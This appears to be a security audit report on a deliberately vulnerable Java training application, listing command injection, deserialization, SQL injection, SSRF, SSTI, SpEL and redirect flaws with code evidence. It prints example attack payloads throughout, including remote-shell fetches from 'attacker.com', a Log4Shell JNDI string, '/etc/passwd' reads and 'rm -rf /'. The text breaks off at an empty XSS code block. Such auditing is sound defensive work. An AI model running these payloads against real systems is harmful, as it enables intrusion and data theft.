
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Insecure RMI Service Configuration (Unrestricted Remote Code Execution)
- **File**: `src/main/java/org/joychou/RMI/Server.java:19-22`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```java
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The RMI server is exposed on port 1099 without any security manager, authentication, or SSL configuration. Java RMI is inherently vulnerable to deserialization attacks: an attacker can connect to the RMI registry and send malicious serialized objects (e.g., using ysoserial payloads) that get deserialized by the server, leading to arbitrary code execution. Additionally, the registry allows remote binding/lookup without authentication, enabling attackers to rebind malicious stubs or exploit known RMI deserialization gadgets. The `UnicastRemoteObject.exportObject` with port 0 exposes the object on a random port, and the registry on 1099 is publicly accessible. This is a classic Java RMI vulnerability that has been widely exploited in real-world attacks (e.g., CVE-2013-2186, CVE-2017-3241). The impact is complete remote code execution with the privileges of the JVM process.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection in `codeInject` endpoint
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
```
- **Explanation**: The `filepath` parameter is directly concatenated into a shell command executed via `sh -c`. An attacker can inject arbitrary commands by supplying input like `; cat /etc/passwd` or `$(whoami)`. The endpoint is unauthenticated and returns command output directly to the response, allowing full remote code execution with the application's privileges.

### [CRITICAL] OS Command Injection in `codeInjectHost` endpoint
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The `Host` HTTP header is attacker-controlled and concatenated into a `curl` command executed via `sh -c`. An attacker can set the header to `; cat /etc/passwd` or `$(id)` to execute arbitrary commands. This is trivially exploitable by sending a crafted HTTP request, leading to full remote code execution.

### [HIGH] OS Command Injection in `codeInjectSec` endpoint (filter bypass)
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:57`
- **CWE**: CWE-78
- **Evidence**:
```java
String filterFilePath = SecurityUtil.cmdFilter(filepath);
if (null == filterFilePath) {
    return "Bad boy. I got u.";
}
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: Although this endpoint applies a filter via `SecurityUtil.cmdFilter`, the filtered value is still concatenated into a shell command. If the filter is incomplete (e.g., only blocks certain characters like `;` or `|` but not newlines, backticks, `$()`, or other shell metacharacters), an attacker can bypass it. For example, input like `$(cat /etc/passwd)` or `\nwhoami` may pass the filter and execute arbitrary commands. The impact is the same as the other endpoints: remote code execution.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS Misconfiguration Reflecting Arbitrary Origin with Credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:27-30`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The application reflects any `Origin` header value directly into the `Access-Control-Allow-Origin` response header while also setting `Access-Control-Allow-Credentials: true`. An attacker can craft a malicious website that sends a request with `Origin: https://evil.com` to this endpoint. The browser will then allow the attacker's site to read the response (which contains sensitive user data) with the victim's cookies included, enabling cross-origin data theft (e.g., account takeover, sensitive data exfiltration).

### [MEDIUM] CORS Misconfiguration with Wildcard Origin
- **File**: `src/main/java/org/joychou/controller/Cors.java:34-37`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
response.setHeader("Access-Control-Allow-Origin", "*");
return info;
```
- **Explanation**: The endpoint sets `Access-Control-Allow-Origin: *` without credentials. While this does not allow cookies, it permits any website to read the response data. If the response contains sensitive information (e.g., user details), any malicious site can fetch and exfiltrate it. This is a permissive CORS policy that violates the principle of least privilege.

### [MEDIUM] CORS Whitelist Bypass via Null Origin
- **File**: `src/main/java/org/joychou/controller/Cors.java:104-116`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
String origin = request.getHeader("Origin");
if (origin != null && SecurityUtil.checkURL(origin) == null) {
    return "Origin is not safe.";
}
response.setHeader("Access-Control-Allow-Origin", origin);
response.setHeader("Access-Control-Allow-Credentials", "true");
```
- **Explanation**: The code only blocks requests when the `Origin` header is non-null and fails the whitelist check. However, if an attacker sends a request with `Origin: null` (which can be triggered by sandboxed iframes or certain redirects), the check is bypassed because `origin != null` is false. The server then reflects `null` as the `Access-Control-Allow-Origin` and sets credentials to true. A malicious site can use a sandboxed iframe to send requests with `Origin: null`, allowing it to read the response with the victim's cookies, defeating the whitelist protection.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java Deserialization leading to Remote Code Execution (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49-50`
- **CWE**: CWE-502
- **Evidence**:
```java
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `rememberMeVul` endpoint reads a Base64-encoded cookie value and directly deserializes it using a standard `ObjectInputStream` without any filtering or validation. An attacker can craft a malicious serialized object (e.g., using ysoserial with CommonsCollections gadget) and Base64-encode it into the `rememberMe` cookie. When the server deserializes it, arbitrary code execution occurs on the server. This is a classic, trivially exploitable RCE vulnerability.

### [HIGH] Unsafe Java Deserialization with Incomplete Blacklist Bypass
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76-77`
- **CWE**: CWE-502
- **Evidence**:
```java
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The `rememberMeBlackClassCheck` endpoint attempts to mitigate deserialization attacks using a blacklist (`AntObjectInputStream`). However, blacklist-based deserialization defenses are inherently incomplete and can be bypassed with alternative gadget chains not covered by the blacklist (e.g., other libraries or newer gadget classes). The endpoint still deserializes untrusted data from the cookie, so if the blacklist is incomplete or outdated, an attacker can achieve RCE. The error message returned to the user (`e.toString()`) also leaks internal class names, aiding attackers in crafting payloads.

### [HIGH] Insecure Jackson Deserialization with Default Typing (Polymorphic Deserialization RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:90-93`
- **CWE**: CWE-502
- **Evidence**:
```java
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `/jackson` endpoint enables Jackson's default typing and deserializes user-supplied `payload` into `Object.class`. This allows polymorphic deserialization where an attacker can specify arbitrary classes in the JSON payload (e.g., `org.jsecurity.realm.jndi.JndiRealmFactory` as shown in the comment) to trigger JNDI injection or other gadget chains, leading to RCE or SSRF. The endpoint is directly reachable via a GET request with a `payload` parameter, making it trivially exploitable.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Fastjson Deserialization RCE (autoType bypass)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The application passes unvalidated user-supplied JSON directly to `JSON.parseObject()` without disabling Fastjson's `autoType` feature or applying a safe `ParserConfig`/`SafeMode`. Fastjson versions prior to 1.2.83 (and many patched versions with bypasses) allow an attacker to supply a `@type` field referencing a gadget class (e.g., `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`, `com.sun.rowset.JdbcRowSetImpl`, or others) to achieve arbitrary code execution, SSRF, or file read. The `main()` method even demonstrates a working `TemplatesImpl` payload that executes `open -a Calculator`. An attacker can POST a similar payload to `/fastjson/deserialize` and achieve Remote Code Execution on the server. The `catch` block returning `e.toString()` also leaks internal error details that aid exploitation.

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path Traversal in File Upload
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62` and `:144`
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
and
```java
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The `getOriginalFilename()` method returns the client-supplied filename, which can contain path traversal sequences like `../../`. The code concatenates this directly with the upload folder path without sanitization. An attacker can upload a file to an arbitrary location on the server filesystem (e.g., `/tmp/../../etc/cron.d/evil` or `/tmp/../../var/www/html/shell.jsp`), potentially achieving remote code execution or overwriting critical system files. This affects both the `/upload` endpoint (line 62) and the `/upload/picture` endpoint (line 144).

### [MEDIUM] Arbitrary File Deletion via Path Traversal
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:107,125,136,148`
- **CWE**: CWE-22
- **Evidence**:
```java
deleteFile(filePath);
```
where `filePath = UPLOADED_FOLDER + fileName;` (line 92) and `fileName` is attacker-controlled.
- **Explanation**: When validation fails, the code calls `deleteFile(filePath)` with a path constructed from the attacker-controlled filename. If the filename contains path traversal sequences (e.g., `../../etc/passwd`), the `deleteFile` method (lines 157-166) will attempt to delete the file at that arbitrary path. An attacker can exploit this to delete arbitrary files on the server (e.g., configuration files, application binaries), causing denial of service or system compromise.

### [MEDIUM] Insecure File Upload Validation Bypass (Content-Type Spoofing)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:90-138`
- **CWE**: CWE-434
- **Evidence**:
```java
String Suffix = fileName.substring(fileName.lastIndexOf(".")); // 获取文件后缀名
String mimeType = multifile.getContentType(); // 获取MIME类型
...
boolean isImageFlag = isImage(excelFile);
```
- **Explanation**: The validation relies on three checks: file extension whitelist, MIME type blacklist, and image content check. However, the MIME type is client-controlled and can be easily spoofed. More critically, the image content check using `ImageIO.read()` only verifies that the file starts with a valid image header. An attacker can craft a polyglot file that is both a valid image (passing `ImageIO.read()`) and contains malicious content (e.g., PHP/JSP code appended after the image data). If the server executes files in the upload directory (e.g., via misconfigured web server), this could lead to remote code execution. The extension whitelist is also bypassable if the web server is configured to execute files with different extensions (e.g., `.php.jpg`).

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] JWT token not invalidated on logout and lacks explicit algorithm restriction
- **File**: `src/main/java/org/joychou/controller/Jwt.java:36-45`
- **CWE**: CWE-345 (Insufficient Verification of Data Authenticity)
- **Evidence**:
```java
if (!CookieUtils.deleteCookie(response, COOKIE_NAME)){
    return String.format("%s cookie delete failed", COOKIE_NAME);
}
String token = JwtUtils.generateTokenByJavaJwt(loginUser);
Cookie cookie = new Cookie(COOKIE_NAME, token);
cookie.setMaxAge(86400);    // 1 DAY
cookie.setSecure(true);
response.addCookie(cookie);
```

- **Explanation**: The `createToken` endpoint deletes the existing cookie and immediately issues a new JWT token without any server-side session management or token revocation mechanism. The JWT is stored only in a client-side cookie, and there is no way to invalidate tokens server-side (e.g., via a token blacklist or short-lived refresh tokens). If a token is stolen (e.g., via XSS or network interception), it remains valid for the full 24-hour `MaxAge` period with no way to revoke it. Additionally, the code relies on `JwtUtils.generateTokenByJavaJwt` without visible enforcement of a specific algorithm (e.g., HS256), which could allow algorithm confusion attacks if the JWT library accepts `none` or asymmetric algorithms. An attacker who obtains a valid token can impersonate the user for up to 24 hours, and the lack of server-side revocation makes this a persistent authentication bypass risk.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell - Remote Code Execution via JNDI Injection
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-502 (Insecure Deserialization) / CWE-917 (Improper Neutralization of Special Elements used in an Expression Language)
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The user-controlled `token` parameter is passed directly to `logger.error()`. If the application uses a vulnerable version of Log4j 2 (before 2.15.0), the string is processed by Log4j's message lookup mechanism. An attacker can send a payload like `${jndi:ldap://attacker.com/exploit}` in the `token` parameter, which triggers a JNDI lookup to an attacker-controlled LDAP/RMI server. This can lead to remote code execution on the server, full system compromise, data exfiltration, or lateral movement within the network. The vulnerability is trivially exploitable without authentication.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Path Traversal leading to arbitrary file read
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25-26`
- **CWE**: CWE-22
- **Evidence**:
```java
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
```
- **Explanation**: The `filepath` parameter is taken directly from user input and passed to `getImgBase64()`, which constructs a `File` object and reads its contents without any validation or sanitization. An attacker can supply a path like `../../../../etc/passwd` to read arbitrary files from the server's filesystem. The file content is Base64-encoded and returned in the HTTP response, allowing the attacker to exfiltrate sensitive files (e.g., `/etc/passwd`, application configs, credentials). The `/path_traversal/sec` endpoint has a filter, but the `/path_traversal/vul` endpoint is completely unprotected.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via QLExpress Expression Injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
...
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/vuln1` endpoint takes the raw HTTP request body and passes it directly to the QLExpress expression engine for execution. QLExpress is a powerful Java expression language that supports arbitrary Java code execution, including class loading, reflection, and instantiation. An attacker can send a crafted request body (as shown in the code comments) to load and execute arbitrary Java classes from a remote URL, achieving full Remote Code Execution (RCE) on the server. The `isPrecise` parameter is set to `true` but this does not prevent security-sensitive operations. The `sec` endpoint mitigates this by enabling `setForbidInvokeSecurityRiskMethods(true)` and whitelisting only `String.length()`, but the `vuln1` endpoint has no such protections.

### [HIGH] Incomplete Security Mitigation in "Secure" Endpoint
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:36-40`
- **CWE**: CWE-184 (Incomplete List of Disallowed Inputs)
- **Evidence**:
```java
QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
QLExpressRunStrategy.addSecureMethod(String.class, "length");
...
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: While the `/sec` endpoint enables security restrictions, the `addSecureMethod` call only whitelists `String.length()`. However, QLExpress's security strategy may not cover all attack vectors. The `setForbidInvokeSecurityRiskMethods(true)` only blocks known dangerous methods (like `System.exit`, `Runtime.exec`, etc.), but attackers can bypass this by using reflection, class loading, or other QLExpress features that are not in the blacklist. For example, an attacker could use `new java.io.File(...)` or other constructors that are not blocked. The whitelist approach is incomplete and does not restrict the expression to only safe operations, leaving the endpoint potentially exploitable despite the mitigation.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` parameter is taken directly from the HTTP request and passed to `Runtime.exec()` without any validation or sanitization. An attacker can inject arbitrary OS commands by sending a request like `/rce/runtime/exec?cmd=whoami;cat /etc/passwd`. This allows full remote code execution with the privileges of the application server.

### [CRITICAL] OS Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/ProcessBuilder")
public String processBuilder(String cmd) {
    ...
    String[] arrCmd = {"/bin/sh", "-c", cmd};
    ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: The `cmd` parameter is passed directly to `/bin/sh -c`, allowing arbitrary shell command execution. An attacker can exploit this by sending a request like `/rce/ProcessBuilder?cmd=id;rm -rf /`. This results in complete remote code execution.

### [CRITICAL] Remote Code Execution via JavaScript Engine (Nashorn)
- **File**: `src/main/java/org/joychou/controller/Rce.java:95-101`
- **CWE**: CWE-94
- **Evidence**:
```java
@GetMapping("/jscmd")
public void jsEngine(String jsurl) throws Exception{
    ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
    Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
    String cmd = String.format("load(\"%s\")", jsurl);
    engine.eval(cmd, bindings);
}
```
- **Explanation**: The `jsurl` parameter is used to load and execute arbitrary JavaScript code from a remote URL. An attacker can host a malicious JavaScript file that calls `java.lang.Runtime.getRuntime().exec()` to execute arbitrary system commands. This is a direct remote code execution vulnerability.

### [CRITICAL] Insecure Deserialization via SnakeYAML
- **File**: `src/main/java/org/joychou/controller/Rce.java:111-114`
- **CWE**: CWE-502
- **Evidence**:
```java
@GetMapping("/vuln/yarm")
public void yarm(String content) {
    Yaml y = new Yaml();
    y.load(content);
}
```
- **Explanation**: The `content` parameter is deserialized using SnakeYAML's default constructor, which allows arbitrary object instantiation. An attacker can craft a YAML payload (e.g., using `!!javax.script.ScriptEngineManager` with a malicious URLClassLoader) to achieve remote code execution. This is a well-known SnakeYAML deserialization vulnerability.

### [CRITICAL] Remote Code Execution via GroovyShell
- **File**: `src/main/java/org/joychou/controller/Rce.java:126-130`
- **CWE**: CWE-94
- **Evidence**:
```java
@GetMapping("groovy")
public void groovyshell(String content) {
    GroovyShell groovyShell = new GroovyShell();
    groovyShell.evaluate(content);
}
```
- **Explanation**: The `content` parameter is directly evaluated as Groovy code. An attacker can send arbitrary Groovy expressions like `"whoami".execute().text` to execute system commands. This provides full remote code execution on the server.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection in JDBC statement concatenation
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
Statement statement = con.createStatement();
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is directly concatenated into a SQL query string and executed via `Statement.executeQuery()`. An attacker can inject arbitrary SQL by sending a crafted `username` parameter (e.g., `' OR '1'='1` or `' UNION SELECT ...`), allowing them to bypass authentication, extract sensitive data (including password hashes), modify data, or perform other database operations. This is a classic SQL injection vulnerability.

### [CRITICAL] SQL Injection in PreparedStatement with string concatenation
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
ResultSet rs = st.executeQuery();
```
- **Explanation**: Although `PreparedStatement` is used, the SQL query is built by concatenating the user-controlled `username` parameter directly into the SQL string before preparing the statement. This defeats the purpose of parameterized queries, as the user input is already part of the SQL syntax when the statement is prepared. An attacker can inject SQL (e.g., `' OR '1'='1`) to retrieve all user records or perform other malicious operations. This is a critical SQL injection vulnerability.

### [HIGH] SQL Injection in MyBatis mapper (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The `username` parameter is passed directly to the MyBatis mapper method `findByUserNameVuln01`. If the corresponding mapper XML uses `${username}` (string substitution) instead of `#{username}` (parameterized), the input is concatenated into the SQL query, allowing SQL injection. The endpoint is exposed and the parameter is user-controlled, enabling attackers to inject SQL (e.g., `' OR '1'='1`) to extract or manipulate data.

### [HIGH] SQL Injection in MyBatis mapper (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: Similar to vuln01, the `username` parameter is passed to `findByUserNameVuln02`. If the mapper uses `${username}` in a LIKE clause (e.g., `WHERE username LIKE '%${username}%'`), the user input is directly embedded into the SQL query, enabling SQL injection. Attackers can inject SQL payloads to bypass filters or extract sensitive data.

### [HIGH] SQL Injection in MyBatis ORDER BY clause (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is passed to `findByUserNameVuln03`, which likely uses `${sort}` in an ORDER BY clause (e.g., `ORDER BY ${sort}`). Since ORDER BY clauses cannot use parameterized placeholders, the user input is directly concatenated into the SQL query. An attacker can inject SQL (e.g., `id desc--` or `id; DROP TABLE users--`) to manipulate the query, potentially causing data loss or extracting information via error-based or blind SQL injection.

## src/main/java/org/joychou/controller/SSRF.java

### [HIGH] Server-Side Request Forgery (SSRF) in multiple endpoints
- **File**: `src/main/java/org/joychou/controller/SSRF.java:45-47, 88-90, 266-268, 278-290, 299-301, 309-315`
- **CWE**: CWE-918
- **Evidence**:
```java
// Line 45-47
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}

// Line 88-90
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}

// Line 266-268
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}

// Line 277-282
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}

// Line 285-290
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}

// Line 298-301
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}

// Line 308-315
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: Multiple endpoints accept a user-controlled `url` parameter and pass it directly to HTTP client libraries without any SSRF protection (no protocol restriction, no IP/hostname validation, no redirect handling). An attacker can supply URLs pointing to internal services (e.g., `http://169.254.169.254/latest/meta-data/`, `http://localhost:8080/admin`, `file:///etc/passwd`) to read internal files, access cloud metadata, or scan internal network. The `DnsRebind` endpoint even disables DNS caching, making DNS rebinding attacks trivial. The "sec" endpoints rely on `SecurityUtil.startSSRFHook()` which may be bypassed via redirects or DNS rebinding.

### [HIGH] SSRF via file protocol in openStream endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-146`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/openStream")
public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
    ...
    URL u = new URL(url);
    int length;
    byte[] bytes = new byte[1024];
    inputStream = u.openStream(); // send request
    outputStream = response.getOutputStream();
    while ((length = inputStream.read(bytes)) > 0) {
        outputStream.write(bytes, 0, length);
    }
    ...
}
```
- **Explanation**: This endpoint directly opens a stream from a user-supplied URL without any validation. An attacker can use `file:///etc/passwd` to read arbitrary local files and have their contents returned in the HTTP response. This is a critical file disclosure vulnerability. The response also sets a `content-disposition` header with a filename derived from the URL, which could be manipulated for header injection or path traversal in the filename.

### [MEDIUM] Potential HTTP Response Splitting via filename header
- **File**: `src/main/java/org/joychou/controller/SSRF.java:123-125`
- **CWE**: CWE-113
- **Evidence**:
```java
String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
// download
response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);
```
- **Explanation**: The `downLoadImgFileName` is derived from the user-controlled `url` parameter without sanitization. If the URL contains CRLF characters (e.g., `http://example.com/file%0d%0aX-Injected: true`), they may be reflected in the `Content-Disposition` header, allowing HTTP response splitting/header injection. This could lead to cache poisoning, XSS, or session fixation attacks.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```java
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();
    VelocityContext context = new VelocityContext();
    context.put("author", "Elliot A.");
    context.put("address", "217 E Broadway");
    context.put("phone", "555-1337");
    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The `template` parameter is taken directly from the HTTP request and passed to `Velocity.evaluate()` without any sanitization or validation. Apache Velocity templates support arbitrary Java code execution through reflection. An attacker can craft a malicious template to execute system commands. For example, the URL in the code comment demonstrates RCE:
  ```
  /ssti/velocity?template=%23set($e=%22e%22);$e.getClass().forName(%22java.lang.Runtime%22).getMethod(%22getRuntime%22,null).invoke(null,null).exec(%22open%20-a%20Calculator%22)
  ```
  This executes `open -a Calculator` on macOS. An attacker can replace this with any command (e.g., `curl attacker.com/shell.sh | sh`, reverse shell, data exfiltration) to fully compromise the server. The vulnerability is trivially exploitable and requires no authentication.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```java
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The `value` parameter is directly passed to `SpelExpressionParser.parseExpression()` without any sanitization or restriction. An attacker can supply a malicious SpEL expression such as `T(java.lang.Runtime).getRuntime().exec("curl attacker.com/shell.sh | sh")` to achieve arbitrary command execution on the server. Since the default `StandardEvaluationContext` is used (implicitly), all Java classes are accessible, enabling full RCE. This is a classic SpEL injection vulnerability.

### [CRITICAL] SpEL Injection via TemplateParserContext leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:39-40`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```java
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
- **Explanation**: The `value` parameter is parsed with `TemplateParserContext`, which allows expressions wrapped in `#{}` to be evaluated. The `StandardEvaluationContext` is explicitly used, which grants full access to Java classes and static methods. An attacker can submit `#{T(java.lang.Runtime).getRuntime().exec('curl attacker.com/evil.sh | sh')}` to execute arbitrary system commands. This is a critical RCE vulnerability.

### [MEDIUM] Incomplete Mitigation in "Secure" Endpoint
- **File**: `src/main/java/org/joychou/controller/SpEL.java:49-52`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```java
@RequestMapping("spel/sec")
public String spel_sec(String value) {
    SimpleEvaluationContext context = SimpleEvaluationContext.forReadOnlyDataBinding().build();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);
    return x.toString();
}
```
- **Explanation**: While `SimpleEvaluationContext` restricts access to dangerous classes, it still allows property access and method calls on objects. An attacker can still perform denial-of-service attacks (e.g., infinite loops) or access sensitive data if any beans are exposed in the context. More importantly, this endpoint still evaluates user-controlled expressions, which can lead to information disclosure or resource exhaustion. The mitigation is incomplete because it does not validate or restrict the expression syntax itself.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect via Unsanitized Redirect Parameter
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-34`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` parameter is directly concatenated into a Spring `redirect:` view. An attacker can supply `url=https://evil.com` (or `//evil.com`, `https://evil.com/%2f..` etc.) to redirect victims to an external malicious site. This enables phishing, credential theft, or malware distribution. The same flaw exists in `setHeader` (line 45) and `sendRedirect` (line 56), which also use the raw parameter without validation.

### [HIGH] Open Redirect via Location Header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:43-45`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The `url` parameter is set directly as the `Location` header without any validation. An attacker can craft a request like `/urlRedirect/setHeader?url=https://evil.com` to perform a 301 redirect to an arbitrary external domain. This can be used for phishing or to bypass security controls that trust redirects from the application.

### [HIGH] Open Redirect via sendRedirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:54-56`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: The `url` parameter is passed directly to `HttpServletResponse.sendRedirect()`. An attacker can supply `url=https://evil.com` or `url=//evil.com` to redirect users to an arbitrary external site. This is a classic open redirect vulnerability that can be exploited for phishing, session token theft, or malware distribution. The safe version at line 86 uses `SecurityUtil.checkURL()` but the vulnerable endpoints do not.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unescaped request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```java
